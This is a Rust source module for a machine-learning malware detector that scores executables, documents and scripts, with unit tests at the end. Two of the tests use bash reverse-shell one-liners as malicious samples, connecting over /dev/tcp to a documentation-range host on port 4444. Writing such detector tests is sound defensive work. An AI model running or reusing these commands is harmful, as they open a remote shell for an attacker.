//! Pure-Rust static machine-learning zero-day malware detection engine (`scour-ml`).
//!
//! Loads a compact, BLAKE3-verified `.scml` multi-specialist GBDT bundle (`Win32`, `Win64`,
//! `DotNet`, `ELF`, `PDF`, `APK`, plus optional `PE`/`All` fallbacks), extracts bit-faithful
//! EMBER-v3 static features in pure Rust (zero C dependencies), evaluates the matching
//! specialist ensemble in microseconds, and produces calibrated probabilities with exact
//! Saabas feature-group explainability.

pub mod authenticode;
pub mod elf_struct;
pub mod features;
pub mod fusion;
pub mod gbdt;
pub mod grayzone;
pub mod ordlookup;
pub mod pe;
pub mod script_feat;

use crate::filetype::Kind;
use crate::url::extract::Policy;
use anyhow::{bail, Context, Result};
pub use gbdt::{EvalOutput, FeatureGroup, GbdtModel, MlBundle, ModelKind};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, OnceLock, RwLock};
use std::time::{Instant, SystemTime};

/// Built-in 7th specialist: 279-tree pure-Rust Scour-Script v2 bagged GBDT+ExtraTrees model
/// (139.6 KiB, 128-dim, Apache-2.0, trained on 16,102 real PowerShell, Bash, Python, JS, PHP,
/// reverse-shell & supply-chain scripts; ROC-AUC 0.9987, 0/585 Ubuntu `/usr/bin` FP).
static EMBEDDED_SCRIPT_SCML: &[u8] = include_bytes!("script_model.scml");

/// Lazily parsed embedded Script specialist bundle (available offline even without `ml.scml`).
pub fn embedded_script_bundle() -> Option<&'static MlBundle> {
    static BUNDLE_CACHE: OnceLock<Option<MlBundle>> = OnceLock::new();
    BUNDLE_CACHE
        .get_or_init(|| MlBundle::from_bytes(EMBEDDED_SCRIPT_SCML).ok())
        .as_ref()
}

/// Lazily parsed embedded Script specialist model (available offline even without `ml.scml`).
pub fn embedded_script_model() -> Option<&'static GbdtModel> {
    embedded_script_bundle().and_then(|b| b.get(ModelKind::Script))
}

/// Evaluate raw bytes using only the built-in embedded Script specialist (useful when `ml.scml`
/// is not yet downloaded).
pub fn evaluate_embedded_script(data: &[u8]) -> Option<MlReport> {
    if data.len() > MAX_ML_BYTES || !script_feat::looks_like_script(data) {
        return None;
    }
    let model = embedded_script_model()?;
    let t0 = Instant::now();
    let feats = script_feat::extract_script_features_dim(data, model.feature_dim as usize);
    Some(build_report(model, &feats, data, t0))
}

/// Files smaller than this cannot carry meaningful binary/document structure for ML scoring.
const MIN_ML_BYTES: usize = 256;
/// Skip ML feature extraction on giant blobs (e.g. ISOs/media) to preserve scan latency budgets.
const MAX_ML_BYTES: usize = 32 << 20;

/// Parse ML policy (`off | report | alert`).
pub fn parse_policy(s: &str) -> Result<Policy> {
    Ok(match s.trim().to_ascii_lowercase().as_str() {
        "off" => Policy::Off,
        "report" => Policy::Report,
        "alert" => Policy::Alert,
        other => bail!("ML policy {other:?}: use off, report or alert"),
    })
}

/// Result of scoring one scanned file (or unpacked inner object) with the ML engine.
#[derive(Clone, Debug)]
pub struct MlReport {
    pub model: ModelKind,
    pub score: f32,
    pub logit: f32,
    pub threshold_report: f32,
    pub threshold_alert: f32,
    pub suspicious: bool,
    pub malicious: bool,
    pub indicator: String,
    /// Top positively contributing feature groups `(group_name, logit_delta)` from Saabas attribution.
    pub top_signals: Vec<(&'static str, f32)>,
    /// Stage-2 gray-zone deep anomaly signals (non-empty only when Stage-2 ran on an ambiguous file).
    pub grayzone_signals: Vec<&'static str>,
    /// Optional inner object path when detected via Recursive Unpack-Then-Score ("X-Ray Vision").
    pub object_path: Option<String>,
    pub elapsed_us: u64,
}

impl MlReport {
    /// Format `"ml"` JSON object matching `scour`'s hand-rolled JSON style.
    pub fn json(&self) -> String {
        let q = crate::http::json_escape;
        let mut sigs = String::from("[");
        for (i, (name, delta)) in self.top_signals.iter().enumerate() {
            if i > 0 {
                sigs.push(',');
            }
            sigs.push_str(&format!("{{\"group\":{},\"contribution\":{delta:.3}}}", q(name)));
        }
        sigs.push(']');
        let gz_field = if self.grayzone_signals.is_empty() {
            String::new()
        } else {
            let arr = self.grayzone_signals.iter().map(|s| q(s)).collect::<Vec<_>>().join(",");
            format!(",\"grayzone_signals\":[{arr}]")
        };
        let obj_field = match &self.object_path {
            Some(p) => format!(",\"object_path\":{}", q(p)),
            None => String::new(),
        };
        format!(
            "{{\"model\":{},\"score\":{:.4},\"threshold_report\":{:.3},\"threshold_alert\":{:.3},\"suspicious\":{},\"malicious\":{},\"indicator\":{},\"elapsed_us\":{},\"top_signals\":{sigs}{gz_field}{obj_field}}}",
            q(self.model.name()),
            self.score,
            self.threshold_report,
            self.threshold_alert,
            self.suspicious,
            self.malicious,
            q(&self.indicator),
            self.elapsed_us,
        )
    }

    /// Short human-readable explanation of top signals (e.g. `"pe_imports +3.4, pe_sections +1.9"`).
    pub fn signals_summary(&self) -> String {
        self.top_signals
            .iter()
            .map(|(g, d)| format!("{g} +{d:.2}"))
            .collect::<Vec<_>>()
            .join(", ")
    }
}

/// Format one `ml-score --json` output line.
pub fn format_score_json(path: &str, rep: Option<&MlReport>) -> String {
    let q = crate::http::json_escape;
    match rep {
        Some(r) => format!("{{\"path\":{},\"ml\":{}}}", q(path), r.json()),
        None => format!("{{\"path\":{},\"ml\":null}}", q(path)),
    }
}

/// Loaded `.scml` bundle with a monotonic `load_id` for result-cache invalidation.
pub struct LoadedMlDb {
    pub load_id: u64,
    pub bundle: MlBundle,
}

static NEXT_ML_LOAD_ID: AtomicU64 = AtomicU64::new(1);

impl LoadedMlDb {
    pub fn load(path: &Path) -> Result<Arc<Self>> {
        let bundle = MlBundle::load_file(path)?;
        Ok(Arc::new(Self {
            load_id: NEXT_ML_LOAD_ID.fetch_add(1, Ordering::Relaxed),
            bundle,
        }))
    }

    pub fn from_bytes(bytes: &[u8]) -> Result<Arc<Self>> {
        let bundle = MlBundle::from_bytes(bytes)?;
        Ok(Arc::new(Self {
            load_id: NEXT_ML_LOAD_ID.fetch_add(1, Ordering::Relaxed),
            bundle,
        }))
    }
}

/// Hot-reloadable ML bundle slot for `scour serve` (mirrors `SimDbSlot` / `UrlDbSlot`).
pub struct MlDbSlot {
    path: Option<PathBuf>,
    state: RwLock<(Option<Arc<LoadedMlDb>>, Option<SystemTime>)>,
}

impl MlDbSlot {
    pub fn open(path: Option<PathBuf>) -> Result<Self> {
        let (db, mtime) = match &path {
            Some(p) if p.exists() => {
                let mt = std::fs::metadata(p).ok().and_then(|m| m.modified().ok());
                (Some(LoadedMlDb::load(p)?), mt)
            }
            Some(p) => bail!("ML model bundle {} does not exist", p.display()),
            None => (None, None),
        };
        Ok(Self {
            path,
            state: RwLock::new((db, mtime)),
        })
    }

    /// Open optional bundle if present on disk; returns empty slot if missing.
    pub fn open_optional(path: Option<PathBuf>) -> Self {
        let (db, mtime) = match &path {
            Some(p) if p.exists() => match LoadedMlDb::load(p) {
                Ok(d) => (Some(d), std::fs::metadata(p).ok().and_then(|m| m.modified().ok())),
                Err(e) => {
                    eprintln!("scour: warning: failed to load ML bundle {}: {e:#}", p.display());
                    (None, None)
                }
            },
            _ => (None, None),
        };
        Self {
            path,
            state: RwLock::new((db, mtime)),
        }
    }

    pub fn current(&self) -> Option<Arc<LoadedMlDb>> {
        self.state.read().unwrap().0.clone()
    }

    pub fn describe(&self) -> String {
        match self.current() {
            Some(d) => format!("{} ({})", d.bundle.summary(), d.bundle.metadata),
            None => "not loaded".to_string(),
        }
    }

    pub fn health_json(&self) -> String {
        let q = crate::http::json_escape;
        let has_embedded_script = embedded_script_model().is_some();
        match self.current() {
            Some(d) => {
                let mut names: Vec<&str> = d.bundle.models.iter().map(|m| m.kind.name()).collect();
                if has_embedded_script && !names.contains(&"script") {
                    names.push("script");
                }
                let models = names.iter().map(|n| q(n)).collect::<Vec<_>>().join(",");
                format!(
                    "{{\"loaded\":true,\"models\":[{models}],\"embedded_script\":{has_embedded_script},\"metadata\":{},\"blake3\":{}}}",
                    q(&d.bundle.metadata),
                    q(&crate::cvd::hex(&d.bundle.blake3)[..16]),
                )
            }
            None => {
                let models = if has_embedded_script { "\"script\"" } else { "" };
                format!(
                    "{{\"loaded\":false,\"models\":[{models}],\"embedded_script\":{has_embedded_script}}}"
                )
            }
        }
    }

    pub fn reload(&self, force: bool) -> Result<bool> {
        let Some(path) = &self.path else {
            return Ok(false);
        };
        if !path.exists() {
            return Ok(false);
        }
        let mt = std::fs::metadata(path).ok().and_then(|m| m.modified().ok());
        if !force {
            let g = self.state.read().unwrap();
            if g.1.is_some() && g.1 == mt {
                return Ok(false);
            }
        }
        let loaded = LoadedMlDb::load(path)?;
        let mut g = self.state.write().unwrap();
        *g = (Some(loaded), mt);
        Ok(true)
    }
}

/// Fast heuristic check for Android APK ZIP packages without decompressing entries.
#[inline]
pub fn looks_like_apk(data: &[u8]) -> bool {
    if data.len() < 64 || !data.starts_with(b"PK\x03\x04") {
        return false;
    }
    let head = &data[..data.len().min(65536)];
    let tail = if data.len() > 65536 {
        &data[data.len() - 65536..]
    } else {
        &[]
    };
    let has_manifest = memchr::memmem::find(head, b"AndroidManifest.xml").is_some()
        || memchr::memmem::find(tail, b"AndroidManifest.xml").is_some();
    if has_manifest {
        return true;
    }
    let has_dex = memchr::memmem::find(head, b"classes.dex").is_some()
        || memchr::memmem::find(tail, b"classes.dex").is_some();
    has_dex
}

/// Route raw file bytes to the best available specialist model in `bundle` and evaluate it.
/// Returns `None` for unsupported file types or files outside `[MIN_ML_BYTES, MAX_ML_BYTES]`.
pub fn evaluate_file(bundle: &MlBundle, data: &[u8], kind_hint: Option<Kind>) -> Option<MlReport> {
    if data.len() > MAX_ML_BYTES {
        return None;
    }
    let t0 = Instant::now();

    // 1. PE files (Win32 / Win64 / DotNet)
    if data.len() >= MIN_ML_BYTES {
        let is_pe = matches!(kind_hint, Some(Kind::Pe)) || (data.len() >= 64 && data.starts_with(b"MZ"));
        if is_pe
            && let Some(sub_kind) = pe::classify_pe(data)
        {
            let model = bundle
                .get(sub_kind)
                .or_else(|| bundle.get(ModelKind::PeFallback))
                .or_else(|| bundle.get(ModelKind::AllFallback))?;
            let (mut feats, _) = pe::extract_pe_features(data);
            if model.feature_dim as usize >= features::FULL_PE_V2_DIM {
                features::append_v2_pe_derived(&mut feats);
            }
            return Some(build_report(model, &feats, data, t0));
        }

        // 2. Linux/Unix ELF executables and shared objects
        let is_elf = matches!(kind_hint, Some(Kind::Elf)) || data.starts_with(b"\x7fELF");
        if is_elf {
            let model = bundle
                .get(ModelKind::Elf)
                .or_else(|| bundle.get(ModelKind::AllFallback))?;
            let feats = if model.feature_dim as usize >= features::GENERIC_V2_DIM {
                features::extract_generic_v2(data)
            } else {
                features::extract_generic(data)
            };
            return Some(build_report(model, &feats, data, t0));
        }

        // 3. PDF documents
        let is_pdf = matches!(kind_hint, Some(Kind::Pdf))
            || data.get(..1024).is_some_and(|h| memchr::memmem::find(h, b"%PDF-").is_some());
        if is_pdf {
            let model = bundle
                .get(ModelKind::Pdf)
                .or_else(|| bundle.get(ModelKind::AllFallback))?;
            let feats = if model.feature_dim as usize >= features::GENERIC_V2_DIM {
                features::extract_generic_v2(data)
            } else {
                features::extract_generic(data)
            };
            return Some(build_report(model, &feats, data, t0));
        }

        // 4. Android APK packages
        if looks_like_apk(data) {
            let model = bundle
                .get(ModelKind::Apk)
                .or_else(|| bundle.get(ModelKind::AllFallback))?;
            let feats = if model.feature_dim as usize >= features::GENERIC_V2_DIM {
                features::extract_generic_v2(data)
            } else {
                features::extract_generic(data)
            };
            return Some(build_report(model, &feats, data, t0));
        }
    }

    // 5. Scripts & supply-chain payloads (Bash, Python, JS, PowerShell, PHP, VBA, HTML <script>)
    // Uses bundle's Script specialist if present, otherwise falls back to built-in embedded specialist.
    if script_feat::looks_like_script(data) {
        let model: Option<&GbdtModel> = match bundle.get(ModelKind::Script) {
            Some(m) => Some(m),
            None => embedded_script_model(),
        };
        if let Some(model) = model {
            let feats = script_feat::extract_script_features_dim(data, model.feature_dim as usize);
            return Some(build_report(model, &feats, data, t0));
        }
    }

    None
}

/// Safe early-exit threshold logit (`sigmoid(-0.8473) ≈ 0.30`, safely below Stage-2 gray-zone
/// `0.35` and every specialist's `threshold_report >= 0.55`). Any file pruned below this bound is
/// mathematically guaranteed unable to trigger gray-zone, suspicious, or malicious verdicts.
const PRUNE_BELOW_LOGIT: f64 = -0.84729786;

fn exact_ml_mode() -> bool {
    static EXACT: OnceLock<bool> = OnceLock::new();
    *EXACT.get_or_init(|| std::env::var_os("SCOUR_ML_EXACT").is_some())
}

fn build_report(model: &GbdtModel, feats: &[f32], raw_data: &[u8], t0: Instant) -> MlReport {
    // Clean fast-path: run 16B FastNode 8-lane ILP walk (with exact safe-prefix early exit
    // below logit -0.8473 / score 0.30 unless `SCOUR_ML_EXACT` is set) and only pay for
    // cold Saabas `evaluate_explained` attribution on files reaching gray-zone/suspicious (`>= 0.35`).
    let prune_bound = if model.kind != ModelKind::Script && !exact_ml_mode() {
        PRUNE_BELOW_LOGIT
    } else {
        f64::NEG_INFINITY
    };
    let (logit, _pruned) = model.predict_logit_pruned(feats, prune_bound);
    let mut score = gbdt::sigmoid(logit);
    let mut top_signals = Vec::new();
    let mut grayzone_signals = Vec::new();

    if score >= 0.35 || score >= model.threshold_report {
        let eval = model.evaluate_explained(feats);
        score = eval.score;
        top_signals = eval.top_positive_groups(4);

        // Stage-2 Gray-Zone Deep Anomaly Analysis (only on ambiguous binary scores)
        if model.kind != ModelKind::Script && score >= 0.35 && score < model.threshold_alert {
            let gz = grayzone::analyze_grayzone(raw_data);
            if gz.score_delta != 0.0 {
                score = (score + gz.score_delta).clamp(0.0, 0.9999);
                grayzone_signals = gz.signals;
            }
        }
    }

    let suspicious = score >= model.threshold_report;
    let malicious = score >= model.threshold_alert;
    let indicator = format!("ML.ZeroDay.{}", model.kind.indicator_family());
    MlReport {
        model: model.kind,
        score,
        logit: logit as f32,
        threshold_report: model.threshold_report,
        threshold_alert: model.threshold_alert,
        suspicious,
        malicious,
        indicator,
        top_signals,
        grayzone_signals,
        object_path: None,
        elapsed_us: t0.elapsed().as_micros() as u64,
    }
}

/// Apply ML alert policy to a scan's `matches` vector (mirrors `sim::apply_alerts`).
pub fn apply_alerts(rep: &MlReport, policy: Policy, matches: &mut Vec<String>, all_match: bool) {
    if policy == Policy::Alert && rep.malicious && (all_match || matches.is_empty()) {
        if !matches.iter().any(|m| m == &rep.indicator) {
            matches.push(rep.indicator.clone());
        }
    }
}

/// Specification for one specialist passed to `scour ml-compile`: `KIND=PATH[:REPORT[:ALERT]]`.
#[derive(Clone, Debug)]
pub struct CompileSpec {
    pub kind: ModelKind,
    pub path: PathBuf,
    pub threshold_report: f32,
    pub threshold_alert: f32,
}

impl CompileSpec {
    pub fn parse(spec: &str) -> Result<Self> {
        let Some((k_str, rest)) = spec.split_once('=') else {
            bail!("bad --model spec {spec:?}: expected KIND=PATH[:REPORT_THR[:ALERT_THR]]");
        };
        let kind = ModelKind::parse(k_str)?;
        // Parse optional trailing `:REPORT[:ALERT]` without breaking Windows drive letters (`C:\...`).
        let parts: Vec<&str> = rest.rsplitn(3, ':').collect();
        let (path_str, report_thr, alert_thr) = match parts.as_slice() {
            [a, r, p] if a.parse::<f32>().is_ok() && r.parse::<f32>().is_ok() => {
                (*p, r.parse::<f32>().unwrap(), a.parse::<f32>().unwrap())
            }
            [r, p] if r.parse::<f32>().is_ok() => {
                let rv = r.parse::<f32>().unwrap();
                (*p, rv, rv.max(0.90))
            }
            _ => (rest, default_report_threshold(kind), default_alert_threshold(kind)),
        };
        Ok(Self {
            kind,
            path: PathBuf::from(path_str),
            threshold_report: report_thr,
            threshold_alert: alert_thr,
        })
    }
}

pub fn default_report_threshold(kind: ModelKind) -> f32 {
    match kind {
        ModelKind::Win32 => 0.77,
        ModelKind::Win64 => 0.85,
        ModelKind::DotNet => 0.90,
        ModelKind::Elf => 0.90,
        ModelKind::Pdf => 0.55,
        ModelKind::Apk => 0.90,
        ModelKind::Script => 0.81,
        ModelKind::PeFallback => 0.75,
        ModelKind::AllFallback => 0.85,
    }
}

pub fn default_alert_threshold(kind: ModelKind) -> f32 {
    match kind {
        ModelKind::Win32 => 0.943,
        ModelKind::Win64 => 0.990,
        ModelKind::DotNet => 0.995,
        ModelKind::Elf => 0.995,
        ModelKind::Pdf => 0.900,
        ModelKind::Apk => 0.990,
        ModelKind::Script => 0.920,
        ModelKind::PeFallback => 0.950,
        ModelKind::AllFallback => 0.985,
    }
}

/// Compile one or more LightGBM `.model` text files into a compact, BLAKE3-verified `.scml` bundle.
/// Supports `+`-separated component paths per specialist (e.g. `elf=a.model+b.model`) to merge
/// diverse bagged GBDT + ExtraTrees ensembles into one zero-overhead specialist.
pub fn compile_bundle(specs: &[CompileSpec], metadata: &str, out_path: &Path) -> Result<usize> {
    if specs.is_empty() {
        bail!("ml-compile requires at least one --model KIND=FILE.model");
    }
    let mut models = Vec::with_capacity(specs.len());
    for sp in specs {
        let raw_str = sp.path.to_string_lossy();
        let parts: Vec<&str> = if !sp.path.exists() && raw_str.contains('+') {
            raw_str.split('+').filter(|s| !s.is_empty()).collect()
        } else {
            vec![raw_str.as_ref()]
        };
        let mut comps = Vec::with_capacity(parts.len());
        for p_str in parts {
            let p = Path::new(p_str);
            let text = std::fs::read_to_string(p)
                .with_context(|| format!("reading LightGBM model {}", p.display()))?;
            let m = GbdtModel::from_lgbm_text(&text, sp.kind, sp.threshold_report, sp.threshold_alert)
                .with_context(|| format!("parsing LightGBM model {}", p.display()))?;
            comps.push(m);
        }
        models.push(GbdtModel::merge_average(comps)?);
    }
    let bundle = MlBundle::new(metadata, models);
    bundle.write_file(out_path)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn murmurhash3_matches_sklearn_vectors() {
        // Verified directly against sklearn.utils.murmurhash3_32(s, seed=0, positive=False)
        assert_eq!(features::murmurhash3_x86_32(b".text", 0), -2097954141);
        assert_eq!(features::murmurhash3_x86_32(b".rdata", 0), 2109480414);
        assert_eq!(features::murmurhash3_x86_32(b"kernel32.dll", 0), 814237301);
        assert_eq!(features::murmurhash3_x86_32(b"kernel32.dll:CreateFileA", 0), 1443906363);
        assert_eq!(features::murmurhash3_x86_32(b".text:MEM_EXECUTE", 0), -1798241538);
        assert_eq!(features::murmurhash3_x86_32(b"123456", 0), -1084167496);

        let mut v = [0.0f32; 50];
        features::feature_hasher_add(&mut v, b".text", 1.0, true);
        features::feature_hasher_add(&mut v, b".rdata", 1.0, true);
        assert_eq!(v[14], 1.0);
        assert_eq!(v[41], -1.0);
    }

    #[test]
    fn scml_roundtrip_and_saabas_attribution() {
        let lgb = "\
tree
version=v4
num_class=1
num_tree_per_iteration=1
label_index=0
max_feature_idx=695
objective=binary sigmoid:1

Tree=0
num_leaves=3
num_cat=0
split_feature=1 519
threshold=6.5 10.5
decision_type=2 2
left_child=-1 -2
right_child=1 -3
leaf_value=-1.0 0.5 2.0
leaf_count=100 50 50
shrinkage=1
end of trees
";
        let m = GbdtModel::from_lgbm_text(lgb, ModelKind::Elf, 0.7, 0.95).unwrap();
        let bundle = MlBundle::new("unit-test", vec![m]);
        let bytes = bundle.serialize().unwrap();
        let loaded = MlBundle::from_bytes(&bytes).unwrap();
        assert_eq!(loaded.metadata, "unit-test");
        let lm = loaded.get(ModelKind::Elf).unwrap();

        let mut x = vec![0.0f32; 696];
        x[1] = 7.2; // > 6.5 -> node 1
        x[519] = 20.0; // > 10.5 -> leaf 2 = 2.0
        let ev = lm.evaluate_explained(&x);
        assert!((ev.logit - 2.0).abs() < 1e-6);
        let contrib_sum: f32 = ev.group_contribs.iter().sum::<f32>() + lm.base_logit;
        assert!((contrib_sum as f64 - ev.logit).abs() < 1e-4, "Saabas sum {contrib_sum} != logit {}", ev.logit);

        // Corrupt a byte -> BLAKE3 integrity error
        let mut bad = bytes.clone();
        let last = bad.len() - 1;
        bad[last] ^= 0xff;
        assert!(MlBundle::from_bytes(&bad).is_err());
    }

    #[test]
    fn evaluate_routing_and_alert_policy() {
        let lgb = "\
tree
version=v4
num_class=1
num_tree_per_iteration=1
label_index=0
max_feature_idx=695
objective=binary sigmoid:1

Tree=0
num_leaves=2
num_cat=0
split_feature=0
threshold=500.0
decision_type=2
left_child=-1
right_child=-2
leaf_value=-4.0 4.0
leaf_count=50 50
shrinkage=1
end of trees
";
        let m = GbdtModel::from_lgbm_text(lgb, ModelKind::Elf, 0.70, 0.95).unwrap();
        let bundle = MlBundle::new("routing-test", vec![m]);

        // Synthetic ELF > 500 bytes -> leaf 1 (+4.0 -> sigmoid = 0.982 >= 0.95)
        let mut big_elf = vec![0x90u8; 1024];
        big_elf[..4].copy_from_slice(b"\x7fELF");
        let rep = evaluate_file(&bundle, &big_elf, None).expect("ELF routed");
        assert_eq!(rep.model, ModelKind::Elf);
        assert!(rep.malicious);
        assert!(rep.suspicious);
        assert_eq!(rep.indicator, "ML.ZeroDay.ELF");
        assert!(rep.json().contains("\"model\":\"elf\""));

        // Report policy leaves matches untouched; Alert policy adds ML.ZeroDay.ELF
        let mut hits = Vec::new();
        apply_alerts(&rep, Policy::Report, &mut hits, false);
        assert!(hits.is_empty());
        apply_alerts(&rep, Policy::Alert, &mut hits, false);
        assert_eq!(hits, vec!["ML.ZeroDay.ELF".to_string()]);

        // Small ELF (300 bytes <= 500) -> leaf 0 (-4.0 -> sigmoid = 0.018 < 0.70)
        let mut small_elf = vec![0x00u8; 300];
        small_elf[..4].copy_from_slice(b"\x7fELF");
        let rep2 = evaluate_file(&bundle, &small_elf, None).expect("small ELF routed");
        assert!(!rep2.suspicious);
        assert!(!rep2.malicious);

        // Plain text file is not routed to ELF specialist
        let txt = vec![b'A'; 1024];
        assert!(evaluate_file(&bundle, &txt, None).is_none());
    }

    #[test]
    fn embedded_script_specialist_detects_revshell_and_allows_benign() {
        let model = embedded_script_model().expect("embedded script_model.scml loads");
        assert_eq!(model.kind, ModelKind::Script);

        let malicious_sh = b"#!/bin/bash\nexec 5<>/dev/tcp/198.51.100.42/4444; cat <&5 | while read line; do $line 2>&5 >&5; done\n";
        let rep = evaluate_embedded_script(malicious_sh).expect("malicious shell scored");
        assert!(rep.malicious, "expected reverse shell malicious, got score={}", rep.score);
        assert_eq!(rep.indicator, "ML.ZeroDay.Script");

        let benign_py = b"#!/usr/bin/env python3\nimport json\ndef format_greeting(name: str) -> str:\n    return json.dumps({'hello': name})\nif __name__ == '__main__':\n    print(format_greeting('world'))\n";
        let rep_clean = evaluate_embedded_script(benign_py).expect("benign python scored");
        assert!(!rep_clean.malicious, "false positive on benign script: score={}", rep_clean.score);
    }

    #[test]
    fn v2_derived_features_and_ensemble_merge_preserve_saabas() {
        let mut elf = vec![0x90u8; 4096];
        elf[..4].copy_from_slice(b"\x7fELF");
        let f_v2 = features::extract_generic_v2(&elf);
        assert_eq!(f_v2.len(), features::GENERIC_V2_DIM);
        assert!(f_v2[696] > 8.0); // ln(4097)

        let m1 = GbdtModel::from_lgbm_text(
            "tree\nversion=v4\nnum_class=1\nnum_tree_per_iteration=1\nlabel_index=0\nmax_feature_idx=727\nobjective=binary sigmoid:1\n\nTree=0\nnum_leaves=2\nnum_cat=0\nsplit_feature=696\nthreshold=5.0\ndecision_type=2\nleft_child=-1\nright_child=-2\nleaf_value=-2.0 4.0\nleaf_count=50 50\nshrinkage=1\nend of trees\n",
            ModelKind::Elf,
            0.70,
            0.95,
        ).unwrap();
        let m2 = GbdtModel::from_lgbm_text(
            "tree\nversion=v4\nnum_class=1\nnum_tree_per_iteration=1\nlabel_index=0\nmax_feature_idx=727\nobjective=binary sigmoid:1\n\nTree=0\nnum_leaves=2\nnum_cat=0\nsplit_feature=696\nthreshold=5.0\ndecision_type=2\nleft_child=-1\nright_child=-2\nleaf_value=-1.0 2.0\nleaf_count=50 50\nshrinkage=1\nend of trees\n",
            ModelKind::Elf,
            0.70,
            0.95,
        ).unwrap();
        let merged = GbdtModel::merge_average(vec![m1, m2]).unwrap();
        let ev = merged.evaluate_explained(&f_v2);
        // Average of 4.0 and 2.0 == 3.0
        assert!((ev.logit - 3.0).abs() < 1e-5, "got logit {}", ev.logit);
        let saabas_sum: f32 = ev.group_contribs.iter().sum::<f32>() + merged.base_logit;
        assert!((saabas_sum as f64 - ev.logit).abs() < 1e-4);
        assert!(ev.group_contribs[FeatureGroup::DerivedStats as usize] > 0.0);
    }

    #[test]
    fn fast_node_f32_threshold_and_ilp_match_exact() {
        // Verify bit-for-bit IEEE-754 threshold equivalence across tricky f64 boundaries.
        let thresholds: &[f64] = &[
            0.0,
            -0.0,
            1e-46,
            -1e-46,
            1.0,
            1.0 + 1e-12,
            1.0 - 1e-12,
            -1.0 + 1e-12,
            -1.0 - 1e-12,
            0.123456789012345,
            -0.123456789012345,
            1e30,
            -1e30,
            f64::INFINITY,
            f64::NEG_INFINITY,
        ];
        for &t in thresholds {
            let tf = gbdt::f64_to_exact_f32_le(t);
            let mut probes = vec![0.0f32, -0.0, 1.0, -1.0, f32::MIN_POSITIVE, -f32::MIN_POSITIVE, f32::MAX, f32::MIN];
            if tf.is_finite() {
                probes.push(tf);
                probes.push(tf.next_up());
                probes.push(tf.next_down());
                probes.push(tf.next_up().next_up());
                probes.push(tf.next_down().next_down());
            }
            for x in probes {
                assert_eq!(
                    x <= tf,
                    (x as f64) <= t,
                    "mismatch for x={x:?} against t={t:?} (tf={tf:?})"
                );
            }
        }

        // Verify 16B FastNode 8-lane ILP predict_logit matches evaluate_explained bit-for-bit on embedded Script v2 (279t).
        let model = embedded_script_model().expect("embedded script_model.scml loads");
        for sample in [
            b"#!/bin/bash\nexec 5<>/dev/tcp/198.51.100.42/4444; cat <&5 | sh\n".as_slice(),
            b"#!/usr/bin/env python3\nprint('hello world')\n".as_slice(),
        ] {
            let feats = script_feat::extract_script_features_dim(sample, model.feature_dim as usize);
            let exact = model.evaluate_explained(&feats).logit;
            let fast = model.predict_logit(&feats);
            assert!((exact - fast).abs() < 1e-5, "exact={exact} vs fast={fast}");
            let (pruned_logit, was_pruned) = model.predict_logit_pruned(&feats, PRUNE_BELOW_LOGIT);
            if exact >= PRUNE_BELOW_LOGIT {
                assert!(!was_pruned, "must never prune sample above bound (exact={exact})");
                assert!((exact - pruned_logit).abs() < 1e-5);
            } else if was_pruned {
                assert!(pruned_logit < PRUNE_BELOW_LOGIT);
            }
        }
    }
}
